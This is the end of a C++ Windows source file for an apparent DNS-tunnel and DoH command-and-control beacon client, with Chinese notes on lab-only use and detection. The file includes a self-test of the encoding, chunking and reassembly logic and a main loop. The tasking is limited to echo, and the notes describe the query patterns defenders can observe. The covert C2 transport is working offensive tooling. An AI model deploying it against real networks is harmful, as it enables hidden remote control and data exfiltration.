        ++checks;
        if (cond) {
            std::printf("SELFTEST PASS %s\n", name);
        } else {
            ++failed;
            std::printf("SELFTEST FAIL %s\n", name);
        }
    };

    // 1) Base32 字母表与填充规则（RFC 4648 §10 测试向量，去掉 '=' 并转小写）
    check(b32_encode_lower("f") == "my", "base32 RFC4648 vector f");
    check(b32_encode_lower("fo") == "mzxq", "base32 RFC4648 vector fo");
    check(b32_encode_lower("foo") == "mzxw6", "base32 RFC4648 vector foo");
    check(b32_encode_lower("foob") == "mzxw6yq", "base32 RFC4648 vector foob");
    check(b32_encode_lower("fooba") == "mzxw6ytb", "base32 RFC4648 vector fooba");
    check(b32_encode_lower("foobar") == "mzxw6ytboi", "base32 RFC4648 vector foobar");
    {
        std::string dec;
        check(b32_decode_strict("mzxw6ytboi", dec) && dec == "foobar", "base32 decode lowercase unpadded");
        check(b32_decode_strict("MZXW6YTBOI", dec) && dec == "foobar", "base32 decode uppercase");
        check(b32_decode_strict("MZXW6YTBOI======", dec) && dec == "foobar", "base32 decode padded");
        check(!b32_decode_strict("mzxw0", dec), "base32 reject 0");
        check(!b32_decode_strict("mzxw1", dec), "base32 reject 1");
        check(!b32_decode_strict("mzxw!", dec), "base32 reject punctuation");
        check(!b32_decode_strict("abc", dec), "base32 reject invalid length mod 8");
        check(!b32_decode_strict("mzxw6=", dec), "base32 reject bad padding");
        check(b32_decode_strict(b32_encode_lower(std::string("\x00\xFF\x10\x7F", 4)), dec) &&
                  dec == std::string("\x00\xFF\x10\x7F", 4),
              "base32 binary roundtrip");
    }

    // 2) Base64url（RFC 4648 §5）：无 '='，'-' '_'，拒绝 '+' '/' 与填充
    check(b64url_encode_nopad("f") == "Zg", "base64url vector f");
    check(b64url_encode_nopad("fo") == "Zm8", "base64url vector fo");
    check(b64url_encode_nopad("foo") == "Zm9v", "base64url vector foo");
    check(b64url_encode_nopad("foobar") == "Zm9vYmFy", "base64url vector foobar");
    check(b64url_encode_nopad(std::string("\xfb\xff\xfe", 3)) == "-__-", "base64url alphabet - and _");
    {
        std::string dec;
        check(b64url_decode_strict("Zm9vYmFy", dec) && dec == "foobar", "base64url decode foobar");
        check(b64url_decode_strict("-__-", dec) && dec == std::string("\xfb\xff\xfe", 3), "base64url decode -__-");
        check(!b64url_decode_strict("Zg==", dec), "base64url reject padding");
        check(!b64url_decode_strict("ab+c", dec), "base64url reject + and /");
        check(!b64url_decode_strict("Zm9v\n", dec), "base64url reject newline");
        check(!b64url_decode_strict("Zh", dec), "base64url reject non-canonical pad bits");
        check(!b64url_decode_strict("a", dec), "base64url reject length mod 4 == 1");
    }

    // 3) 标准 Base64（RFC 4648 §4，D03 enc=b64 用）：必须带 '='，严格拒绝非规范输入
    check(b64_std_encode("f") == "Zg==", "base64 standard vector f");
    check(b64_std_encode("foobar") == "Zm9vYmFy", "base64 standard vector foobar");
    {
        std::string dec;
        check(b64_std_decode_strict("Zg==", dec) && dec == "f", "base64 standard decode padded");
        check(!b64_std_decode_strict("Zg", dec), "base64 standard reject missing padding");
        check(!b64_std_decode_strict("Zg=", dec), "base64 standard reject short group");
        check(!b64_std_decode_strict("Zm9v\n", dec), "base64 standard reject newline");
        check(!b64_std_decode_strict("Zh==", dec), "base64 standard reject non-canonical pad bits");
    }

    // 4) 子域标签编码：精确布局、长度限制、非法字符
    {
        std::string qname;
        std::string why;
        check(build_qname("t.lab.test", 0, 1, 0, 1, "f", qname, why) && qname == "0-1.0-1.my.t.lab.test",
              "qname exact layout 0-1.0-1.my.t.lab.test");
        QnameParts p;
        check(parse_qname(qname, "t.lab.test", p, why) && p.env_seq == 0 && p.env_total == 1 && p.idx == 0 &&
                  p.count == 1 && p.chunk == "f",
              "qname parse roundtrip");
        check(parse_qname("0-1.0-1.MY.T.LAB.TEST", "t.lab.test", p, why) && p.chunk == "f", "qname case-insensitive parse");
        check(!parse_qname("0-1.0-1.mz!w6.t.lab.test", "t.lab.test", p, why), "qname reject illegal label char");
        check(!parse_qname("2-2.0-1.my.t.lab.test", "t.lab.test", p, why), "qname reject seq >= total");
        check(!parse_qname("0-1025.0-1.my.t.lab.test", "t.lab.test", p, why), "qname reject total > 1024");
        check(!parse_qname("0-1.0-2.my.t.lab.test", "t.lab.test", p, why) || p.count == 2, "qname accept count from label");
        check(!parse_qname("0-1.0-1.my.other.test", "t.lab.test", p, why), "qname reject wrong suffix");
        std::string lab64(64, 'a');
        check(!parse_qname("0-1.0-1." + lab64 + ".t.lab.test", "t.lab.test", p, why), "qname reject label > 63");
        std::string long_label(60, 'a');
        std::string long_name = "0-1.0-1." + long_label + "." + long_label + "." + long_label + "." + long_label + ".t.lab.test";
        check(long_name.size() > 253 && !parse_qname(long_name, "t.lab.test", p, why), "qname reject FQDN > 253");
        std::string why_dom;
        check(!valid_hostname_labels(std::string(64, 'a') + ".lab.test", false, why_dom), "domain reject label > 63");
        check(!valid_hostname_labels("t!.lab.test", false, why_dom), "domain reject illegal char");
        check(!valid_hostname_labels("-bad.lab.test", false, why_dom), "domain reject leading hyphen");
        std::string over_chunk(129, 'x');
        check(!build_qname("t.lab.test", 0, 1, 0, 1, over_chunk, qname, why), "qname reject chunk > 128 raw bytes");
        std::string real_qname;
        const std::string big(128, '\xA5');
        check(build_qname("t.lab.test", 1023, 1024, 1023, 1024, big, real_qname, why) && real_qname.size() <= 253,
              "qname worst-case fits 253 chars");
    }

    // 5) 标签 → 分片 → 乱序/重复/缺片重组（同一信封的多个 DNS 块）
    {
        const std::string env = make_beacon_json("a1b2c3d4e5f60718", 1797897600000LL);
        const std::vector<std::string> chunks = chunk_bytes(env, 32);
        check(chunks.size() >= 4, "chunking beacon into multiple DNS chunks");
        std::vector<QnameParts> parts;
        std::string why;
        bool all_ok = true;
        for (size_t i = 0; i < chunks.size(); ++i) {
            std::string qname;
            if (!build_qname("t.lab.test", 0, 1, static_cast<int>(i), static_cast<int>(chunks.size()), chunks[i], qname, why)) {
                all_ok = false;
                break;
            }
            const std::vector<std::string> labs = split_by_char(qname, '.');
            for (const std::string& l : labs) {
                if (l.empty() || l.size() > 63) all_ok = false;
            }
            QnameParts p;
            if (!parse_qname(qname, "t.lab.test", p, why)) {
                all_ok = false;
                break;
            }
            parts.push_back(p);
        }
        check(all_ok, "build and parse every chunk qname");
        DnsChunkAssembler asm1;
        std::string complete;
        std::string assem_why;
        std::string chunk_data;
        bool assembled = false;
        // 乱序送入：从最后一块倒序到第一块
        for (size_t k = parts.size(); k-- > 0;) {
            const DnsChunkAssembler::Status s = asm1.add(parts[k], chunk_data, assem_why);
            if (s == DnsChunkAssembler::kComplete) {
                complete = chunk_data;
                assembled = true;
            }
        }
        check(assembled && complete == env, "DNS chunk reassembly out of order");
        // 重复块幂等：再次送入同一块返回 kBuffered，不覆盖、不报错
        DnsChunkAssembler asm2;
        chunk_data.clear();
        const auto s0 = asm2.add(parts[0], chunk_data, assem_why);
        const auto s0dup = asm2.add(parts[0], chunk_data, assem_why);
        check(s0 == DnsChunkAssembler::kBuffered && s0dup == DnsChunkAssembler::kBuffered, "DNS chunk duplicate idx idempotent");
        // 缺片：只送前 count-1 块，不 complete
        DnsChunkAssembler asm3;
        for (size_t i = 0; i + 1 < parts.size(); ++i) {
            if (asm3.add(parts[i], chunk_data, assem_why) == DnsChunkAssembler::kComplete) assembled = false;
        }
        check(asm3.has_pending(0, 1), "DNS chunk missing idx stays pending");
        // 冲突：同 idx 不同内容 → kError 并丢弃集合
        DnsChunkAssembler asm4;
        QnameParts bad = parts[0];
        bad.chunk = parts[0].chunk + "X";
        asm4.add(parts[0], chunk_data, assem_why);
        check(asm4.add(bad, chunk_data, assem_why) == DnsChunkAssembler::kError, "DNS chunk duplicate idx different content rejected");
        // 缺块后补上最后一块 → complete
        DnsChunkAssembler asm5;
        assembled = false;
        for (size_t i = 0; i + 1 < parts.size(); ++i) asm5.add(parts[i], chunk_data, assem_why);
        if (asm5.add(parts.back(), chunk_data, assem_why) == DnsChunkAssembler::kComplete && chunk_data == env) assembled = true;
        check(assembled, "DNS chunk late missing piece completes");
    }

    // 6) D03 信封分片重组：三片 result 示例（D03 §5.3）、乱序、重复、冲突、缺片超时
    {
        const std::string sid = "a1b2c3d4e5f60718";
        const std::string tid = "0f1e2d3c4b5a6978";
        auto make_frag = [&](int seq, int total, const std::string& enc, const std::string& data, const char* type, int rc,
                             const char* err) {
            Json o = make_envelope_base(type, sid, tid, seq, total, enc.c_str(), 1797897603000LL);
            o.set("rc", Json::make_int(rc));
            o.set("err", Json::make_str(err));
            o.set("data", Json::make_str(data));
            return dump_json_str(o);
        };
        const std::string f0 = make_frag(0, 3, "utf8", "stdout:", "result", 0, "E_OK");
        const std::string f1 = make_frag(1, 3, "utf8", "ok\nuser", "result", 0, "E_OK");
        const std::string f2 = make_frag(2, 3, "utf8", "=alice\n", "result", 0, "E_OK");
        auto parse_ok = [&](const std::string& s, Envelope& e) {
            ErrInfo ei;
            return parse_envelope(s, 1048576, e, ei);
        };
        Envelope e0, e1, e2;
        check(parse_ok(f0, e0) && parse_ok(f1, e1) && parse_ok(f2, e2), "parse three result fragments");
        Reassembler ra;
        ErrInfo ei;
        CompleteMessage done;
        std::string note;
        check(ra.feed(e2, ei, &done, note) == Reassembler::kBuffered, "reasm seq2 first buffered");
        check(ra.feed(e0, ei, &done, note) == Reassembler::kBuffered, "reasm seq0 second buffered");
        check(ra.feed(e1, ei, &done, note) == Reassembler::kComplete && done.payload == "stdout:ok\nuser=alice\n" &&
                  done.tid == tid && done.type == "result",
              "reasm out of order completes with payload");
        // 重复 seq 相同内容幂等、不报错
        Reassembler rb;
        rb.feed(e0, ei, &done, note);
        rb.feed(e0, ei, &done, note);
        check(note.find("duplicate") != std::string::npos, "reasm duplicate identical seq idempotent");
        rb.feed(e1, ei, &done, note);
        check(rb.feed(e2, ei, &done, note) == Reassembler::kComplete, "reasm completes after duplicate");
        // 重复 seq 不同内容 → E_FRAG 并丢弃缓冲
        Reassembler rc2;
        rc2.feed(e0, ei, &done, note);
        // 构造同 seq 不同 data 的合法信封
        const std::string f0b = make_frag(0, 3, "utf8", "DIFFERENT", "result", 0, "E_OK");
        Envelope e0b;
        parse_ok(f0b, e0b);
        check(rc2.feed(e0b, ei, &done, note) == Reassembler::kError && ei.code == "E_FRAG" && !rc2.has_pending(sid, tid),
              "reasm duplicate seq different content E_FRAG and buffer dropped");
        // 头部冲突：total 不一致
        Reassembler rd;
        rd.feed(e0, ei, &done, note);
        const std::string f1bad = make_frag(1, 4, "utf8", "x", "result", 0, "E_OK");
        Envelope e1bad;
        parse_ok(f1bad, e1bad);
        check(rd.feed(e1bad, ei, &done, note) == Reassembler::kError && ei.code == "E_FRAG", "reasm header conflict E_FRAG");
        // 缺片 + 120 秒超时：从首片到达起算，sweep 后删除缓冲并返回 E_TIMEOUT 计数
        Reassembler re;
        re.feed(e0, ei, &done, note);
        re.feed(e2, ei, &done, note);
        std::vector<std::pair<std::string, std::string>> dropped;
        check(re.sweep(steady_now_ms() + kReasmTimeoutMs - 1000, dropped) == 0, "reasm not timed out before 120s");
        check(re.sweep(steady_now_ms() + kReasmTimeoutMs + 1000, dropped) == 1 && dropped.size() == 1 &&
                  dropped[0].first == sid && dropped[0].second == tid && !re.has_pending(sid, tid),
              "reasm timeout 120s drops buffer (E_TIMEOUT)");
        // 超时后迟到分片按新缓冲处理，不直接交付
        check(re.feed(e1, ei, &done, note) == Reassembler::kBuffered && re.has_pending(sid, tid),
              "reasm late fragment after timeout starts new buffer");
        // b64 分片：每片独立标准 Base64，解码后按 seq 拼接
        const std::string b0 = make_frag(0, 2, "b64", b64_std_encode("AB"), "result", 0, "E_OK");
        const std::string b1 = make_frag(1, 2, "b64", b64_std_encode("CD"), "result", 0, "E_OK");
        Envelope eb0, eb1;
        parse_ok(b0, eb0);
        parse_ok(b1, eb1);
        Reassembler rf;
        rf.feed(eb1, ei, &done, note);
        check(rf.feed(eb0, ei, &done, note) == Reassembler::kComplete && done.payload == "ABCD", "reasm b64 fragments");
        // b64 非法 → E_VERIFY
        const std::string b_bad = make_frag(0, 2, "b64", "not-base64!!", "result", 0, "E_OK");
        Envelope ebb;
        parse_ok(b_bad, ebb);
        Reassembler rg;
        check(rg.feed(ebb, ei, &done, note) == Reassembler::kError && ei.code == "E_VERIFY", "reasm invalid b64 E_VERIFY");
        // json 不允许分片 → E_FRAG
        Json jo = make_envelope_base("task", sid, tid, 0, 2, "json", 1797897603000LL);
        Json jd = Json::make_obj();
        jd.set("command", Json::make_str("echo"));
        jo.set("data", std::move(jd));
        Envelope ej;
        ErrInfo jei;
        check(!parse_envelope(dump_json_str(jo), 1048576, ej, jei) && jei.code == "E_FRAG", "envelope json fragmented E_FRAG");
        // total / seq 越界
        {
            Json o = make_envelope_base("task", sid, tid, 0, 1025, "utf8", 1797897603000LL);
            o.set("data", Json::make_str("x"));
            Envelope x;
            ErrInfo xei;
            check(!parse_envelope(dump_json_str(o), 1048576, x, xei) && xei.code == "E_FRAG", "envelope total 1025 E_FRAG");
            Json o2 = make_envelope_base("task", sid, tid, 2, 2, "utf8", 1797897603000LL);
            o2.set("data", Json::make_str("x"));
            check(!parse_envelope(dump_json_str(o2), 1048576, x, xei) && xei.code == "E_FRAG", "envelope seq>=total E_FRAG");
        }
    }

    // 7) 信封字段校验与错误短码
    {
        const std::string good = make_result_json("a1b2c3d4e5f60718", "0f1e2d3c4b5a6978", 0, "E_OK", "ok", 1797897600000LL);
        Envelope e;
        ErrInfo ei;
        check(parse_envelope(good, 1048576, e, ei) && e.type == "result" && e.rc == 0 && e.err == "E_OK", "envelope valid result");
        auto bad = [&](const std::string& s, const char* code) {
            Envelope x;
            ErrInfo xei;
            return !parse_envelope(s, 1048576, x, xei) && xei.code == code;
        };
        Json o = Json::make_obj();
        o.set("v", Json::make_int(2));
        o.set("type", Json::make_str("beacon"));
        o.set("sid", Json::make_str("a1b2c3d4e5f60718"));
        o.set("tid", Json::make_str(""));
        o.set("seq", Json::make_int(0));
        o.set("total", Json::make_int(1));
        o.set("enc", Json::make_str("json"));
        o.set("ts", Json::make_int(1));
        o.set("data", Json::make_obj());
        check(bad(dump_json_str(o), "E_VERSION"), "envelope v!=1 E_VERSION");
        o.set("v", Json::make_int(1));
        o.set("type", Json::make_str("bogus"));
        check(bad(dump_json_str(o), "E_TYPE"), "envelope unknown type E_TYPE");
        o.set("type", Json::make_str("beacon"));
        o.set("sid", Json::make_str("A1B2C3D4E5F60718"));
        check(bad(dump_json_str(o), "E_ARG"), "envelope uppercase sid E_ARG");
        o.set("sid", Json::make_str("a1b2c3d4e5f60718"));
        o.set("enc", Json::make_str("hex"));
        check(bad(dump_json_str(o), "E_ARG"), "envelope unknown enc E_ARG");
        o.set("enc", Json::make_str("json"));
        o.set("data", Json::make_null());
        check(!bad(dump_json_str(o), "x"), "envelope json data may be any JSON value");
        const std::string mismatch = make_result_json("a1b2c3d4e5f60718", "0f1e2d3c4b5a6978", 3, "E_OK", "x", 1);
        check(bad(mismatch, "E_ARG"), "envelope rc/err mismatch E_ARG");
        const std::string err_ok = make_error_json("a1b2c3d4e5f60718", "", 0, "E_OK", "x", 1);
        check(bad(err_ok, "E_ARG"), "envelope error with E_OK E_ARG");
        check(bad("\xEF\xBB\xBF" + good, "E_JSON"), "envelope reject UTF-8 BOM E_JSON");
        check(bad("{\"v\":1,\"v\":1}", "E_JSON"), "envelope duplicate key E_JSON");
        check(bad(good, "E_JSON") == false, "envelope good json not rejected");
        Envelope big;
        ErrInfo bei;
        check(!parse_envelope(good, 16, big, bei) && bei.code == "E_FRAME", "envelope exceeds max_frame E_FRAME");
    }

    // 8) DoH 查询构造与 base64url（含 RFC 8484 §4.1.1 的 GET 示例）
    {
        std::string wire;
        std::string why;
        check(build_dns_query("www.example.com", 1, 0, wire, why) &&
                  b64url_encode_nopad(wire) == "AAABAAABAAAAAAAAA3d3dwdleGFtcGxlA2NvbQAAAQAB",
              "DoH query matches RFC 8484 GET example");
        check(wire.size() == 33 && static_cast<unsigned char>(wire[0]) == 0 && static_cast<unsigned char>(wire[1]) == 0 &&
                  static_cast<unsigned char>(wire[2]) == 0x01 && static_cast<unsigned char>(wire[3]) == 0x00 &&
                  static_cast<unsigned char>(wire[4]) == 0 && static_cast<unsigned char>(wire[5]) == 1 &&
                  static_cast<unsigned char>(wire[11]) == 0,
              "DoH query header ID=0 flags=0x0100 QDCOUNT=1 ARCOUNT=0");
        std::string wire_txt;
        check(build_dns_query("0-1.0-1.mzxw6.t.lab.test", 16, 0, wire_txt, why), "build TXT query for tunnel qname");
        check(read_u16(wire_txt, wire_txt.size() - 4) == 16 && read_u16(wire_txt, wire_txt.size() - 2) == 1,
              "TXT query QTYPE=16 QCLASS=1");
        check(build_doh_get_object("/dns-query", wire) == "/dns-query?dns=AAABAAABAAAAAAAAA3d3dwdleGFtcGxlA2NvbQAAAQAB",
              "DoH GET object ?dns=base64url");
        check(build_doh_get_object("/dns-query?x=1", wire).find("&dns=AAAB") != std::string::npos,
              "DoH GET object appends &dns when query exists");
        const std::string enc = b64url_encode_nopad(wire);
        check(enc.find('=') == std::string::npos && enc.find('+') == std::string::npos && enc.find('/') == std::string::npos,
              "base64url has no padding, + or /");
        DohUrl u;
        check(parse_doh_url("https://127.0.0.1:8443/dns-query", u, why) && u.host == "127.0.0.1" && u.port == 8443 &&
                  u.path_query == "/dns-query",
              "parse DoH url");
        check(!parse_doh_url("http://127.0.0.1/dns-query", u, why), "DoH url rejects http scheme");
        check(!parse_doh_url("https://user:pass@127.0.0.1/dns-query", u, why), "DoH url rejects userinfo");
        check(!parse_doh_url("https://127.0.0.1/dns-query#frag", u, why), "DoH url rejects fragment");
    }

    // 9) DNS 线缆响应解析：压缩指针、TXT 多字符串拼接、A 记录 4 字节块、NXDOMAIN、TC
    {
        // 构造响应：ID=0、QR=1 RD=1 RA=1 RCODE=0、QD=1、AN=2
        std::string resp;
        append_u16(resp, 0);
        append_u16(resp, 0x8180);
        append_u16(resp, 1);
        append_u16(resp, 2);
        append_u16(resp, 0);
        append_u16(resp, 0);
        const size_t qname_off = resp.size();
        const std::string qn = "0-1.0-1.mzxw6.t.lab.test";
        for (const std::string& lab : split_by_char(qn, '.')) {
            resp.push_back(static_cast<char>(lab.size()));
            resp += lab;
        }
        resp.push_back('\0');
        append_u16(resp, 16);
        append_u16(resp, 1);
        // Answer 1：TXT，名字用指向偏移 qname_off 的压缩指针，两条 character-string "hello" + "world"
        append_u16(resp, 0xC000 | static_cast<unsigned int>(qname_off));
        append_u16(resp, 16);
        append_u16(resp, 1);
        append_u32(resp, 0);
        const size_t rdlen_pos = resp.size();
        append_u16(resp, 0);
        const size_t rd_start = resp.size();
        resp.push_back(5);
        resp += "hello";
        resp.push_back(5);
        resp += "world";
        const size_t rdlen = resp.size() - rd_start;
        resp[rdlen_pos] = static_cast<char>((rdlen >> 8) & 0xFF);
        resp[rdlen_pos + 1] = static_cast<char>(rdlen & 0xFF);
        // Answer 2：A，名字用指针，RDATA 1.2.3.4
        append_u16(resp, 0xC000 | static_cast<unsigned int>(qname_off));
        append_u16(resp, 1);
        append_u16(resp, 1);
        append_u32(resp, 0);
        append_u16(resp, 4);
        resp.push_back(1);
        resp.push_back(2);
        resp.push_back(3);
        resp.push_back(4);
        DnsMsgInfo info;
        std::string why;
        check(parse_dns_response(resp, 0, info, why) && info.rcode == 0 && info.txt_records.size() == 1 &&
                  info.txt_records[0] == "helloworld" && info.a_bytes == std::string("\x01\x02\x03\x04", 4) &&
                  info.min_ttl == 0,
              "wire response parse TXT multi-string + A 4-byte + compression pointer");
        // ID 不匹配
        DnsMsgInfo info2;
        check(!parse_dns_response(resp, 1234, info2, why), "wire response reject ID mismatch");
        // NXDOMAIN（RCODE=3）
        std::string nx = resp;
        nx[3] = static_cast<char>(0x83);  // 0x8180 -> 0x8183
        DnsMsgInfo info3;
        check(parse_dns_response(nx, 0, info3, why) && info3.rcode == 3, "wire response NXDOMAIN rcode=3 parsed");
        // TC 截断位（0x8380）
        std::string tc = resp;
        tc[2] = static_cast<char>(0x83);  // 0x8180 -> 0x8380（TC=1）
        DnsMsgInfo info4;
        check(parse_dns_response(tc, 0, info4, why) && info4.tc, "wire response TC bit parsed");
        // 截断报文
        DnsMsgInfo info5;
        check(!parse_dns_response("abc", 0, info5, why), "wire response reject truncated header");
        // TXT 多字符串拼接超单字符串：两条 255 字节字符串在同一条 TXT 中
        std::string bigresp;
        append_u16(bigresp, 0);
        append_u16(bigresp, 0x8180);
        append_u16(bigresp, 0);  // 无 question，直接 1 条 answer（仅自检解析器用）
        append_u16(bigresp, 1);
        append_u16(bigresp, 0);
        append_u16(bigresp, 0);
        bigresp.push_back('\0');  // 根名字
        append_u16(bigresp, 16);
        append_u16(bigresp, 1);
        append_u32(bigresp, 0);
        const std::string s255a(255, 'A');
        const std::string s255b(255, 'B');
        append_u16(bigresp, 512);
        bigresp.push_back(static_cast<char>(255));
        bigresp += s255a;
        bigresp.push_back(static_cast<char>(255));
        bigresp += s255b;
        DnsMsgInfo info6;
        check(parse_dns_response(bigresp, 0, info6, why) && info6.txt_records.size() == 1 &&
                  info6.txt_records[0] == s255a + s255b,
              "wire TXT two 255-byte character-strings concatenated");
        // TXT 载荷解码：原始 JSON / Base32 / 非法
        const std::string env = make_beacon_json("a1b2c3d4e5f60718", 1797897600000LL);
        std::string out_text;
        check(decode_txt_envelope_text(env, out_text, why) && out_text == env, "TXT decode raw JSON envelope");
        check(decode_txt_envelope_text(b32_encode_lower(env), out_text, why) && out_text == env, "TXT decode base32 envelope");
        check(!decode_txt_envelope_text("not an envelope!!", out_text, why), "TXT decode rejects garbage");
        const std::string a_ack("\x00\x00\x00\x02", 4);
        check(a_ack.size() == 4 && read_u32(a_ack, 0) == 2, "A record 4-byte short ack big-endian value");
    }

    // 10) 任务数据校验与 echo 骨架（不联网、不创建进程）
    {
        Json d;
        std::string jerr;
        check(parse_json_object_strict("{\"command\":\"echo\",\"args\":[\"a\",\"b c\"],\"timeout_s\":30}", d, jerr), "task json parse");
        std::string cmd;
        std::vector<std::string> args;
        std::string why;
        check(validate_task_data(d, cmd, args, why) && cmd == "echo" && args.size() == 2 && join_args(args) == "a b c",
              "task data validate + echo join");
        Json d2;
        parse_json_object_strict("{\"command\":\"\",\"args\":[]}", d2, jerr);
        check(!validate_task_data(d2, cmd, args, why), "task empty command rejected");
        Json d3;
        parse_json_object_strict("{\"command\":\"echo\",\"args\":\"x\"}", d3, jerr);
        check(!validate_task_data(d3, cmd, args, why), "task args non-array rejected");
        // 用 Reassembler 走一遍单分片 task json 交付
        Json task = make_envelope_base("task", "a1b2c3d4e5f60718", "0f1e2d3c4b5a6978", 0, 1, "json", 1797897601200LL);
        Json td = Json::make_obj();
        td.set("command", Json::make_str("echo"));
        Json ta = Json::make_arr();
        ta.arr.push_back(Json::make_str("hello"));
        td.set("args", std::move(ta));
        td.set("timeout_s", Json::make_int(30));
        task.set("data", std::move(td));
        Envelope te;
        ErrInfo tei;
        check(parse_envelope(dump_json_str(task), 1048576, te, tei), "single task envelope parses");
        Reassembler rt;
        CompleteMessage tm;
        std::string note;
        check(rt.feed(te, tei, &tm, note) == Reassembler::kComplete && tm.type == "task" && tm.tid == "0f1e2d3c4b5a6978",
              "single task delivered complete");
        Config dummy;
        dummy.session_id = "a1b2c3d4e5f60718";
        std::string c_out;
        int trc = 1;
        const std::string res = process_task_skeleton(dummy, tm, c_out, trc);
        check(trc == 0 && c_out == "echo" && res.find("\"type\":\"result\"") != std::string::npos &&
                  res.find("\"data\":\"hello\"") != std::string::npos && res.find("\"rc\":0") != std::string::npos &&
                  res.find("\"err\":\"E_OK\"") != std::string::npos,
              "echo skeleton produces D03 result rc=0 E_OK");
        Json td2 = Json::make_obj();
        td2.set("command", Json::make_str("whoami"));
        Json task2 = make_envelope_base("task", "a1b2c3d4e5f60718", "0f1e2d3c4b5a6978", 0, 1, "json", 1797897601200LL);
        task2.set("data", std::move(td2));
        CompleteMessage tm2;
        tm2.type = "task";
        tm2.sid = "a1b2c3d4e5f60718";
        tm2.tid = "0f1e2d3c4b5a6978";
        tm2.enc = "json";
        tm2.payload = "{\"command\":\"whoami\"}";
        const std::string res2 = process_task_skeleton(dummy, tm2, c_out, trc);
        check(trc == 1 && res2.find("\"rc\":1") != std::string::npos && res2.find("\"err\":\"E_ARG\"") != std::string::npos,
              "non-echo command returns rc=1 E_ARG without executing");
    }

    // 11) 配置边界函数：主机名校验与 DoH URL 校验（不读取配置、不联网）
    {
        std::string why;
        DohUrl u;
        check(parse_doh_url("https://doh.lab.test/dns-query", u, why) && u.port == 443 && u.host == "doh.lab.test",
              "DoH url default port 443");
        check(!parse_doh_url("https://127.0.0.1:99999/dns-query", u, why), "DoH url reject port > 65535");
        check(!parse_doh_url("https://[::1]:8443/dns-query", u, why), "DoH url reject IPv6 literal in skeleton");
        check(valid_hostname_labels("t.lab.test", false, why), "valid tunnel domain t.lab.test");
        check(!valid_hostname_labels("t..lab.test", false, why), "reject empty label in domain");
    }

    std::printf("SELFTEST %s (%d checks, %d failed)\n", failed == 0 ? "OK" : "FAILED", checks, failed);
    return failed == 0 ? 0 : 3;
}

}  // namespace

int main(int argc, char** argv) {
    SetConsoleCtrlHandler(ctrl_handler, TRUE);
    for (int i = 1; i < argc; ++i) {
        const std::string a = argv[i];
        if (a == "--help" || a == "-h") {
            print_usage();
            return 0;
        }
    }
    for (int i = 1; i < argc; ++i) {
        if (std::string(argv[i]) == "--selftest") return run_selftest();
    }
    try {
        const Config cfg = load_config(argc, argv);
        g_log_level = level_rank(cfg.log_level);
        g_session_id_for_log = cfg.session_id;
        Transport tr;
        tr.cfg = &cfg;
        tr.doh = (cfg.mode == "doh");
        if (tr.doh) {
            std::string why;
            if (!parse_doh_url(cfg.doh_url, tr.doh_url, why)) fatal(1, "E_ARG", "doh_url invalid: " + why);
            g_remote = tr.doh_url.host + ":" + std::to_string(tr.doh_url.port);
            tr.tls.pin_hex = cfg.tls_pin_sha256;
            tr.tls.host_w = utf8_to_wide(tr.doh_url.host);
            if (!cfg.tls_ca.empty()) {
                std::string ca_why;
                if (!load_ca_store(cfg.tls_ca, tr.tls.ca_store, ca_why)) {
                    fatal(3, "E_VERIFY", "TLS_CA unusable: " + ca_why);
                }
            }
            tr.hSession = WinHttpOpen(kUserAgent, WINHTTP_ACCESS_TYPE_NO_PROXY, WINHTTP_NO_PROXY_NAME,
                                      WINHTTP_NO_PROXY_BYPASS, 0);
            if (!tr.hSession) fatal(2, "E_NET", "WinHttpOpen failed: " + std::to_string(GetLastError()));
            // 解析/连接/发送/接收四类超时：5s / 5s / 10s / 15s（毫秒）
            WinHttpSetTimeouts(tr.hSession, 5000, 5000, 10000, 15000);
        } else {
            g_remote = cfg.resolver_ip;
            std::string detail;
            if (!resolver_is_configured(cfg.resolver_ip, detail)) {
                if (detail.find("configured DNS servers") != std::string::npos) {
                    fatal(1, "E_ARG", "system resolver list does not contain RESOLVER_IP " + cfg.resolver_ip + " (" + detail +
                                          "); set the lab adapter DNS or use --mode doh");
                }
                log_event("WARN", "resolver.unverified", 0, "cannot read system DNS server list: " + detail, "", cfg.session_id, "");
            }
        }
        log_event("INFO", "config.loaded", 0,
                  "config loaded: mode=" + cfg.mode + " tunnel_domain=" + cfg.tunnel_domain +
                      " chunk_size=" + std::to_string(cfg.chunk_size) + " max_frame=" + std::to_string(cfg.max_frame) +
                      " interval=" + std::to_string(cfg.beacon_interval) + " jitter=" + std::to_string(cfg.jitter) +
                      " log_level=" + cfg.log_level + " doh_method=" + cfg.doh_method + " tls_pin=" +
                      (cfg.tls_pin_sha256.empty() ? "none" : "set") + " tls_ca=" +
                      (cfg.tls_ca.empty() ? "none" : cfg.tls_ca),
                  "", cfg.session_id, "");
        const int rc = run_loop(cfg, tr);
        if (tr.hSession) WinHttpCloseHandle(tr.hSession);
        if (tr.tls.ca_store) CertCloseStore(tr.tls.ca_store, 0);
        return rc;
    } catch (const Fatal& f) {
        log_event("ERROR", "fatal", f.exit_code, f.msg, f.code, g_session_id_for_log, "");
        return f.exit_code;
    } catch (const std::exception& e) {
        log_event("ERROR", "fatal", 2, std::string("unexpected exception: ") + e.what(), "E_INTERNAL", g_session_id_for_log, "");
        return 2;
    }
}
```

条件：仅在已授权隔离靶场或本地回环环境对自建权威/测试解析器与自建或明确授权的 DoH 端点运行；`<TUNNEL_DOMAIN>` 只用 `*.lab.test` 等保留测试域并委派到自建权威，`<RESOLVER_IP>` 只填靶场本地解析器，`<DOH_URL>` 只填自建端点或已授权测试解析器；DoH 必须提供 `<TLS_CA>` 或 `<TLS_PIN_SHA256>`，不提供跳过校验的开关；不针对公共递归解析器或第三方 DoH 服务。
检测/噪声：传统 DNS 模式产生对 `<RESOLVER_IP>` 的周期性 TXT 查询（每轮按 `<CHUNK_SIZE>` 切成若干（默认 64 字节时 `beacon` 约 3 个）长且高熵的 base32 子域，应答为 TXT 或 NXDOMAIN，重传时同一 QNAME 在约 0.5 s/1.5 s 后重复），DoH 模式产生到 `<DOH_URL>` 的短连接 HTTPS 请求（`Accept`/`Content-Type: application/dns-message`，请求体为 wire-format DNS 报文或 `?dns=` 参数），以及 `stderr` 上的 JSON 日志与 `dns.query` 里的完整查询名；DNS 隧道本身在解析日志与主机侧都很显眼，检测观测见「对应检测观测」，库内规则需按环境白名单核对误报。

